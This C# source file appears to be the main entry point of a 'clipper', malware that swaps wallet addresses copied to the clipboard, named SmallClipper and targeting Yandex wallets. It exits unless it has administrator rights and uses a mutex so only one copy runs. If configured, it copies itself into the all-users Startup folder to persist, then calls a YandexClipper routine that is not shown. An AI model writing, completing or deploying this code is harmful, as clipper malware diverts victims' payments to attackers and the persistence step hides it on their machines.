
using System.Security.Principal;
using System.Security.AccessControl;
using System.Threading;
using System;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Runtime.CompilerServices;
using System.Text;
namespace SmallClipper{
    class Program
    {
        static void Main()
        {
            var assembly = Assembly.GetExecutingAssembly();
            var s = assembly.GetManifestResourceStream("Clipper.Settings.autorun.txt");
            var r = new StreamReader(s, Encoding.UTF8);
            string isAutorun = r.ReadToEnd();
            bool autorun = bool.Parse(isAutorun); //change if you need


            bool isAdmin = new WindowsPrincipal(WindowsIdentity.GetCurrent())
                .IsInRole(WindowsBuiltInRole.Administrator);
            if (isAdmin == false)
            {
                Environment.Exit(0);
            }

            var mutex = new System.Threading.Mutex(true, "Thelastclipper", out bool createdNew);
            if (!createdNew) return;
            if (autorun == true)
            {
                string self = Process.GetCurrentProcess().MainModule.FileName;
                string dest = Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.CommonStartup),
                    Path.GetFileName(self)
                );
                File.Copy(self, dest, overwrite: true);
            }
            ///Logic
            var s1 = assembly.GetManifestResourceStream("Clipper.Settings.yandex_wallet.txt");
            var r1 = new StreamReader(s1, Encoding.UTF8);
            string isYandexWallet = r1.ReadToEnd();

            bool yandex_wallet = bool.Parse(isYandexWallet);
            if (yandex_wallet == true)
            {
                var yandexclipper = new YandexWallet();
                yandexclipper.YandexClipper();
            }
            
        }
    }
}